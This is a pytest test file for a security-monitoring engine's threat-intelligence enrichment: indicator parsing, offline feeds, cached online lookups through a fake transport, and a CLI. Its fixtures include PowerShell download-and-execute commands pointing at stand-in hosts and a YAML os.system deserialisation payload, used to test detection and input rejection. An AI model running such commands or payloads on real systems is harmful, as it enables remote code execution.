"""Threat-intelligence enrichment (Phase 7): indicators, offline feeds, expiry, online lookups
(with a fake transport: no test uses the network), severity hook and CLI."""

import dataclasses
import hashlib
import json
from datetime import date, datetime, timedelta, timezone

import pytest
from builders import C2_IP, POWERSHELL, connection, dns_query, only, process, script_block
from scenario6_dataset import DATASET_PATH

from soc_engine.correlation import correlate
from soc_engine.datasets import MANIFEST
from soc_engine.parser import parse_file
from soc_engine.rules import run_rules
from soc_engine.severity import assess_incident
from soc_engine.threatintel import (
    DEFAULT_FEEDS_PATH,
    Indicator,
    IntelStore,
    enrich_incident,
    intel_matches,
    load_feeds,
    normalise,
)
from soc_engine.threatintel import __main__ as cli
from soc_engine.threatintel.cache import LookupCache
from soc_engine.threatintel.feeds import read_plain_feed
from soc_engine.threatintel.indicators import describe, event_indicators, guess_kind
from soc_engine.threatintel.online import (
    AbuseIPDB,
    OnlineLookup,
    VirusTotal,
    configured_providers,
    shareable,
)

STORE = load_feeds()
TEST_HASH = hashlib.sha256(b"soc-platform TEST indicator: not malware").hexdigest()
WINWORD = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
ACTIVITY_DAY = date(2026, 1, 12)
KEY = "test-key-never-real"


@pytest.fixture(scope="module")
def scenario():
    events = list(parse_file(DATASET_PATH))
    incidents = correlate(run_rules(events), events)
    return incidents, [enrich_incident(incident, STORE) for incident in incidents]


def incident_of(events):
    return only(correlate(run_rules(events), events))


class FakeTransport:
    """Stands in for the network: records each request and returns canned answers."""

    def __init__(self, answers):
        self.answers = answers  # list of (status, body dict), used in order
        self.calls = []

    def __call__(self, url, headers, timeout):
        self.calls.append((url, headers))
        status, body = self.answers[min(len(self.calls), len(self.answers)) - 1]
        return status, json.dumps(body).encode("utf-8")


def abuse_answer(score, reports=12):
    return 200, {"data": {
        "ipAddress": "192.0.2.1", "isPublic": True, "abuseConfidenceScore": score, "countryCode": "NL",
        "usageType": "Data Center/Web Hosting/Transit", "isp": "Example Hosting", "isTor": False,
        "totalReports": reports, "lastReportedAt": "2026-12-01T10:00:00+00:00",
    }}


def vt_answer(malicious, suspicious=0):
    stats = {"harmless": 60, "malicious": malicious, "suspicious": suspicious, "timeout": 0, "undetected": 10}
    return 200, {"data": {"type": "ip_address", "id": "x", "attributes": {"last_analysis_stats": stats, "reputation": -5}}}


# ---------------------------------------------------------------- indicators


@pytest.mark.parametrize(
    ("kind", "value", "expected"),
    [
        ("ip", " 2001:DB8::0001 ", "2001:db8::1"),
        ("cidr", "203.0.113.7/24", "203.0.113.0/24"),
        ("domain", "CDN.Example.NET.", "cdn.example.net"),
        ("url", "HTTP://user:secret@Payload.Example.org:8080/Stage2.ps1#part", "http://payload.example.org:8080/Stage2.ps1"),
        ("url", "https://[2001:db8::1]/x", "https://[2001:db8::1]/x"),
        ("sha256", TEST_HASH.upper(), TEST_HASH),
    ],
)
def test_values_are_normalised(kind, value, expected):
    assert normalise(kind, value) == Indicator(kind, expected)


@pytest.mark.parametrize(
    ("kind", "value"),
    [("ip", "999.1.1.1"), ("domain", "DESKTOP-7Q2X"), ("domain", "203.0.113.80"), ("domain", "-"),
     ("url", "ftp://example.org/x"), ("url", "http:///nohost"), ("md5", "abc"), ("hash", TEST_HASH)],
)
def test_invalid_values_are_refused(kind, value):
    with pytest.raises(ValueError):
        normalise(kind, value)


def test_url_credentials_are_never_kept():
    assert "secret" not in normalise("url", "https://admin:secret@example.org/").value


@pytest.mark.parametrize(
    ("value", "kind"),
    [("http://example.org/a", "url"), ("203.0.113.9", "ip"), ("198.51.100.0/24", "cidr"),
     ("a" * 32, "md5"), ("b" * 40, "sha1"), (TEST_HASH, "sha256"), ("payload.example.org", "domain")],
)
def test_plain_feed_values_get_the_right_kind(value, kind):
    assert guess_kind(value) == kind


@pytest.mark.parametrize(
    ("indicator", "text"),
    [
        (Indicator("ip", "203.0.113.80"), "documentation address"),
        (Indicator("ip", "10.10.20.21"), "private address"),
        (Indicator("ip", "127.0.0.1"), "loopback"),
        (Indicator("ip", "1.1.1.1"), "public internet address"),
        (Indicator("domain", "cdn.example.net"), "reserved example name"),
        (Indicator("domain", "dc01.lab.local"), "internal name"),
        (Indicator("sha256", TEST_HASH), "SHA256 file hash"),
    ],
)
def test_each_indicator_is_described_before_any_lookup(indicator, text):
    assert text in describe(indicator)


def test_indicators_are_found_in_every_kind_of_event():
    found = {
        (indicator.kind, indicator.value, field)
        for event in (
            connection(0, C2_IP, 443),
            dns_query(1, "CDN.example.net"),
            dataclasses.replace(process(2, POWERSHELL, "powershell -c iwr http://payload.example.org/a.ps1"),
                                hashes={"SHA256": TEST_HASH, "IMPHASH": "0" * 32}),
            script_block(3, "IEX (iwr 'https://203.0.113.9/b.ps1')"),
        )
        for indicator, field in event_indicators(event)
    }

    assert ("ip", "203.0.113.80", "dst_ip") in found
    assert ("ip", "10.10.10.20", "src_ip") in found
    assert ("domain", "cdn.example.net", "DNS query") in found
    assert ("sha256", TEST_HASH, "SHA256 hash") in found
    assert ("url", "http://payload.example.org/a.ps1", "URL in command line") in found
    assert ("domain", "payload.example.org", "host of a URL in command line") in found
    assert ("ip", "203.0.113.9", "host of a URL in script block") in found
    assert not any(kind == "imphash" or value == "0" * 32 for kind, value, _ in found)  # IMPHASH is not a file hash


# ---------------------------------------------------------------- offline feeds


def test_the_committed_feed_holds_only_planted_test_indicators():
    assert STORE.feeds == ["local-test-iocs"]
    assert len(STORE.records) == 7
    for record in STORE.records:
        assert record.test and record.description.startswith("TEST indicator")
        assert describe(record.indicator).startswith(("documentation", "reserved example", "SHA256", "web")), record


@pytest.mark.parametrize(
    ("indicator", "via", "active"),
    [
        (Indicator("ip", "203.0.113.80"), "exact match", True),
        (Indicator("ip", "203.0.113.50"), "exact match", False),  # expired in 2025
        (Indicator("ip", "198.51.100.77"), "network 198.51.100.0/24", True),
        (Indicator("domain", "cdn.payload.example.org"), "parent domain payload.example.org", True),
        (Indicator("url", "http://payload.example.org/stage2.ps1"), "exact match", True),
        (Indicator("sha256", TEST_HASH), "exact match", True),
    ],
)
def test_lookups_match_exactly_by_network_or_by_parent_domain(indicator, via, active):
    match = only(STORE.lookup(indicator, ACTIVITY_DAY))

    assert (match.via, match.active) == (via, active)


def test_lookups_do_not_overmatch():
    assert STORE.lookup(Indicator("domain", "example.org"), ACTIVITY_DAY) == []  # a parent never matches its child
    assert STORE.lookup(Indicator("domain", "notpayload.example.org"), ACTIVITY_DAY) == []
    assert STORE.lookup(Indicator("ip", "2001:db8::1"), ACTIVITY_DAY) == []


def test_expiry_is_judged_on_the_day_of_the_activity():
    c2 = Indicator("ip", "203.0.113.80")

    assert only(STORE.lookup(c2, date(2026, 12, 31))).active
    assert not only(STORE.lookup(c2, date(2027, 1, 1))).active


def write_feeds(tmp_path, feed_settings: str, files: dict[str, str]) -> object:
    for name, content in files.items():
        # newline="\n" keeps the bytes exactly as written (Windows would turn \n into \r\n).
        (tmp_path / name).write_text(content, encoding="utf-8", newline="\n")
    path = tmp_path / "feeds.yml"
    path.write_text(feed_settings, encoding="utf-8")
    return path


HEADER = "indicator,type,verdict,category,confidence,first_seen,expires,description,reference\n"


@pytest.mark.parametrize(
    ("settings", "content", "problem"),
    [
        ("feeds:\n  - {name: a, path: a.csv, format: csv, colour: red}\n", HEADER, "unknown setting"),
        ("feeds:\n  - {name: a, format: csv}\n", HEADER, "needs a name, a path and a format"),
        ("feeds:\n  - {name: a, path: a.csv, format: xml}\n", HEADER, "format must be csv or plain"),
        ("feeds:\n  - {name: a, path: ../a.csv, format: csv}\n", HEADER, "is outside"),
        ("feeds:\n  - {name: a, path: a.csv, format: csv, sha256: '00'}\n", HEADER, "does not match the pin"),
        ("feeds: [\n", HEADER, "not valid YAML"),
        ("feeds: !!python/object/apply:os.system ['echo hi']\n", HEADER, "not valid YAML"),
        ("sources: []\n", HEADER, "must hold one setting"),
        ("feeds:\n  - {name: a, path: a.csv, format: csv}\n", "ioc,type\n", "the CSV header must be"),
        ("feeds:\n  - {name: a, path: a.csv, format: csv}\n",
         HEADER + "203.0.113.1,ip,bad,c2,high,,2026-12-31,,\n", "verdict must be one of"),
        ("feeds:\n  - {name: a, path: a.csv, format: csv}\n",
         HEADER + "203.0.113.1,ip,malicious,c2,certain,,2026-12-31,,\n", "confidence must be one of"),
        ("feeds:\n  - {name: a, path: a.csv, format: csv}\n",
         HEADER + "203.0.113.1,ip,malicious,,high,,2026-12-31,,\n", "category is required"),
        ("feeds:\n  - {name: a, path: a.csv, format: csv}\n",
         HEADER + "203.0.113.1,ip,malicious,c2,high,,,,\n", "need an expiry date"),
        ("feeds:\n  - {name: a, path: a.csv, format: csv}\n",
         HEADER + "203.0.113.1,ip,malicious,c2,high,,31/12/2026,,\n", "must be a date"),
        ("feeds:\n  - {name: a, path: a.csv, format: csv}\n",
         HEADER + "999.0.0.1,ip,malicious,c2,high,,2026-12-31,,\n", "line 2"),
        ("feeds:\n  - {name: a, path: a.txt, format: plain}\n", "203.0.113.1\n", "a plain feed needs"),
    ],
)
def test_invalid_feeds_are_refused(tmp_path, settings, content, problem):
    path = write_feeds(tmp_path, settings, {"a.csv": content, "a.txt": content})

    with pytest.raises(ValueError, match=problem):
        load_feeds(path)


def test_a_pinned_plain_snapshot_loads(tmp_path):
    snapshot = "# example blocklist\n203.0.113.7  # a comment\n\nbad.example.net\n" + "c" * 64 + "\n"
    pin = hashlib.sha256(snapshot.encode("utf-8")).hexdigest()
    settings = (
        "feeds:\n  - name: blocklist\n    path: list.txt\n    format: plain\n"
        f"    sha256: {pin}\n    verdict: malicious\n    category: botnet\n    confidence: medium\n"
        "    expires: 2026-12-31\n    source: a public feed\n"
    )

    store = load_feeds(write_feeds(tmp_path, settings, {"list.txt": snapshot}))

    assert [(r.indicator.kind, r.indicator.value) for r in store.records] == [
        ("ip", "203.0.113.7"), ("domain", "bad.example.net"), ("sha256", "c" * 64),
    ]
    assert all(r.feed == "blocklist" and not r.test and r.reference == "a public feed" for r in store.records)


def test_plain_feed_lines_are_numbered_in_errors():
    settings = {"verdict": "malicious", "category": "c2", "confidence": "high", "expires": "2026-12-31"}

    with pytest.raises(ValueError, match="line 3"):
        read_plain_feed("# header\n203.0.113.7\nnot a valid name!\n", "feed", settings)


# ---------------------------------------------------------------- enriching incidents


def test_scenario6_planted_indicators_are_enriched_offline(scenario):
    _, enrichments = scenario
    attack = {item.indicator.value: item for item in enrichments[0]}

    assert [item.verdict for item in enrichments[0][:2]] == ["malicious", "malicious"]  # flagged first
    c2 = attack["203.0.113.80"]
    assert c2.seen_in() == "dst_ip in A5 PY-NET-002, A6 PY-NET-001 (7 events)"
    assert only(c2.active_matches).record.category == "command-and-control"
    assert attack["cdn.example.net"].sightings[0].field == "DNS query"
    guessing = attack["203.0.113.50"]  # matched, but the entry had expired
    assert guessing.verdict is None and not only(guessing.matches).active
    assert attack["10.10.20.21"].note.startswith("private address") and not attack["10.10.20.21"].matches
    assert enrichments[1] == []  # the Run key alert has no IPs, names or hashes


def test_threat_intelligence_raises_confidence_not_severity(scenario):
    incidents, enrichments = scenario
    matches = intel_matches(enrichments[0])

    before = assess_incident(incidents[0])
    after = assess_incident(incidents[0], intel_matches=matches)

    assert len(matches) == 2
    assert matches[1].startswith("203.0.113.80 (dst_ip in A5 PY-NET-002, A6 PY-NET-001 (7 events)) is on local-test-iocs")
    assert (before.confidence.points, after.confidence.points) == (85, 100)
    assert after.severity == before.severity
    intel = next(factor for factor in after.confidence.factors if factor.name == "threat intelligence")
    assert intel.points == 20 and "planted TEST indicator" in intel.reason


def test_planted_hash_url_and_domain_are_found_in_alerts():
    office_child = dataclasses.replace(
        process(0, POWERSHELL, "powershell.exe -nop -c Get-Date", parent_image=WINWORD), hashes={"SHA256": TEST_HASH},
    )
    download = script_block(30, "IEX (New-Object Net.WebClient).DownloadString('http://payload.example.org/stage2.ps1')")

    events = [office_child, download]
    incidents = correlate(run_rules(events), events)  # two incidents: nothing links the alerts
    flagged = {(item.indicator.kind, item.indicator.value): item
               for incident in incidents for item in enrich_incident(incident, STORE) if item.verdict}

    assert set(flagged) == {
        ("sha256", TEST_HASH), ("url", "http://payload.example.org/stage2.ps1"), ("domain", "payload.example.org"),
    }
    assert flagged[("sha256", TEST_HASH)].sightings[0].alert.endswith("PY-PS-003")


@pytest.mark.parametrize("file_name", [item.local_path.name for item in MANIFEST])
def test_planted_indicators_never_match_real_public_data(dataset_file, file_name):
    events = list(parse_file(dataset_file(file_name)))

    for incident in correlate(run_rules(events), events):
        assert intel_matches(enrich_incident(incident, STORE)) == []


def test_empty_store_finds_nothing(scenario):
    incidents, _ = scenario

    assert intel_matches(enrich_incident(incidents[0], IntelStore())) == []


# ---------------------------------------------------------------- online lookups (fake network)


@pytest.mark.parametrize(
    ("indicator", "allowed"),
    [
        (Indicator("ip", "1.1.1.1"), True),
        (Indicator("ip", "10.10.20.21"), False),  # private
        (Indicator("ip", "203.0.113.80"), False),  # documentation
        (Indicator("domain", "microsoft.com"), True),
        (Indicator("domain", "dc01.lab.local"), False),  # internal
        (Indicator("domain", "cdn.example.net"), False),  # reserved
        (Indicator("url", "https://microsoft.com/a"), False),  # URLs never
        (Indicator("sha256", TEST_HASH), True),
    ],
)
def test_only_public_indicators_may_leave_the_machine(indicator, allowed):
    assert (shareable(indicator) is None) == allowed


def test_abuseipdb_request_and_verdicts():
    provider = AbuseIPDB(KEY, FakeTransport([]))

    url, headers = provider.request(Indicator("ip", "1.1.1.1"))

    assert url == "https://api.abuseipdb.com/api/v2/check?ipAddress=1.1.1.1&maxAgeInDays=90"
    assert headers == {"Key": KEY, "Accept": "application/json"}
    assert provider.interpret(*abuse_answer(100))[0] == "malicious"
    assert provider.interpret(*abuse_answer(40))[0] == "suspicious"
    verdict, summary = provider.interpret(*abuse_answer(0, reports=0))
    assert verdict == "clean" and summary.startswith("abuse confidence 0/100 from 0 report(s) in 90 days")
    error = provider.interpret(429, {"errors": [{"detail": "Daily rate limit of 1000 requests exceeded.", "status": 429}]})
    assert error == ("error", "lookup failed: HTTP 429: Daily rate limit of 1000 requests exceeded.")


def test_virustotal_requests_and_verdicts():
    provider = VirusTotal(KEY, FakeTransport([]))

    assert provider.request(Indicator("domain", "microsoft.com"))[0] == "https://www.virustotal.com/api/v3/domains/microsoft.com"
    url, headers = provider.request(Indicator("sha256", TEST_HASH))
    assert url == f"https://www.virustotal.com/api/v3/files/{TEST_HASH}" and headers["x-apikey"] == KEY
    assert provider.interpret(*vt_answer(5))[0] == "malicious"
    assert provider.interpret(*vt_answer(1))[0] == "suspicious"
    assert provider.interpret(*vt_answer(0)) == ("clean", "0 of 70 engines say malicious, 0 suspicious; community reputation -5")
    assert provider.interpret(404, {"error": {"code": "NotFoundError", "message": "x"}})[0] == "unknown"
    assert provider.interpret(429, {"error": {"code": "QuotaExceededError", "message": "x"}}) == (
        "error", "lookup failed: HTTP 429: QuotaExceededError")


def test_lookups_are_cached_rate_limited_capped_and_never_leak_the_key(tmp_path):
    transport = FakeTransport([vt_answer(5), vt_answer(0), vt_answer(0)])
    waits = []
    clock = iter(range(0, 1000, 2))  # each request "takes" 2 seconds
    lookup = OnlineLookup([VirusTotal(KEY, transport)], LookupCache(tmp_path / "cache.json"), max_lookups=2,
                          sleep=waits.append, clock=lambda: next(clock))

    first = lookup.lookup(Indicator("ip", "1.1.1.1"))
    again = lookup.lookup(Indicator("ip", "1.1.1.1"))
    second = lookup.lookup(Indicator("domain", "microsoft.com"))
    third = lookup.lookup(Indicator("ip", "8.8.8.8"))
    private = lookup.lookup(Indicator("ip", "10.0.0.5"))

    assert first[0].verdict == "malicious" and not first[0].cached
    assert again[0].cached and len(transport.calls) == 2  # the repeat came from the cache
    assert second[0].verdict == "clean"
    assert waits and 0 < waits[0] <= 15  # waited before the second request (4 per minute)
    assert third == [] and "run limit" in lookup.skipped[0]
    assert private == [] and lookup.withheld == ["10.0.0.5: not a public address"]
    assert all("10.0.0.5" not in url for url, _ in transport.calls)
    assert KEY not in (tmp_path / "cache.json").read_text(encoding="utf-8")
    assert KEY not in repr(first) + first[0].summary


def test_errors_are_not_cached(tmp_path):
    transport = FakeTransport([(429, {"error": {"code": "QuotaExceededError", "message": "x"}}), vt_answer(0)])
    lookup = OnlineLookup([VirusTotal(KEY, transport)], LookupCache(tmp_path / "cache.json"), sleep=lambda s: None)

    assert lookup.lookup(Indicator("ip", "1.1.1.1"))[0].verdict == "error"
    assert lookup.lookup(Indicator("ip", "1.1.1.1"))[0].verdict == "clean"  # asked again, not cached
    assert len(transport.calls) == 2


def test_cache_entries_expire_and_a_broken_cache_is_ignored(tmp_path):
    path = tmp_path / "sub" / "cache.json"
    start = datetime(2026, 12, 7, tzinfo=timezone.utc)
    cache = LookupCache(path)
    cache.put("VirusTotal", "ip", "1.1.1.1", {"verdict": "clean", "summary": "x"}, start)

    assert LookupCache(path).get("VirusTotal", "ip", "1.1.1.1", start + timedelta(hours=23))["verdict"] == "clean"
    assert LookupCache(path).get("VirusTotal", "ip", "1.1.1.1", start + timedelta(days=2)) is None
    path.write_text("{not json", encoding="utf-8")
    assert LookupCache(path).entries == {}


def test_providers_come_from_keys_in_the_environment_or_env_file(tmp_path):
    env_file = tmp_path / ".env"
    env_file.write_text("# keys\nABUSEIPDB_API_KEY='from-file'\nVIRUSTOTAL_API_KEY=\n", encoding="utf-8")

    from_file = configured_providers({}, env_file)
    both = configured_providers({"VIRUSTOTAL_API_KEY": "from-env"}, env_file)

    assert [p.name for p in from_file] == ["AbuseIPDB"]  # an empty value is no key
    assert [p.name for p in both] == ["AbuseIPDB", "VirusTotal"]
    assert configured_providers({}, tmp_path / "missing.env") == []
    with pytest.raises(ValueError, match="no API key"):
        AbuseIPDB("")


# ---------------------------------------------------------------- command line


def test_cli_shows_matches_and_the_confidence_change(capsys):
    assert cli.main([str(DATASET_PATH)]) == 0

    out = capsys.readouterr().out
    assert "checked 5 indicators (1 domain, 3 IPs, 1 SHA256 hash) against local-test-iocs" in out
    assert "  MALICIOUS  ip      203.0.113.80  seen: dst_ip in A5 PY-NET-002, A6 PY-NET-001 (7 events)" in out
    assert "EXPIRED 2025-09-01, so it does not count" in out
    assert "  confidence: high 85 -> high 100; priority P1 -> P1" in out


def test_cli_json(capsys):
    assert cli.main([str(DATASET_PATH), "--json"]) == 0

    first, second = (json.loads(line) for line in capsys.readouterr().out.splitlines())
    assert (first["indicators_checked"], len(first["intel_matches"]), first["confidence_after"]) == (5, 2, 100)
    assert [item["indicator"] for item in first["enrichments"]] == ["cdn.example.net", "203.0.113.80", "203.0.113.50"]
    assert second["enrichments"] == [] and second["priority_after"] == "P2"


def test_cli_online_needs_keys_and_uses_the_providers(capsys, monkeypatch, tmp_path):
    monkeypatch.setattr(cli, "configured_providers", lambda: [])  # never the real keys of this machine
    assert cli.main([str(DATASET_PATH), "--online"]) == 1
    assert "needs ABUSEIPDB_API_KEY" in capsys.readouterr().err

    transport = FakeTransport([abuse_answer(90)])
    monkeypatch.setattr(cli, "configured_providers", lambda: [AbuseIPDB(KEY, transport)])
    monkeypatch.setattr(cli, "LookupCache", lambda: LookupCache(tmp_path / "cache.json"))
    assert cli.main([str(DATASET_PATH), "--online"]) == 0
    captured = capsys.readouterr()
    assert transport.calls == []  # scenario 6 holds only private and documentation addresses
    assert "4 indicator(s) withheld" in captured.err  # 3 IPs and the reserved name; the hash is not an IP


def test_cli_reports_bad_input(capsys, tmp_path):
    assert cli.main([str(DATASET_PATH), "--feeds", str(tmp_path / "missing.yml")]) == 1
    assert "error:" in capsys.readouterr().err
    assert DEFAULT_FEEDS_PATH.is_file()
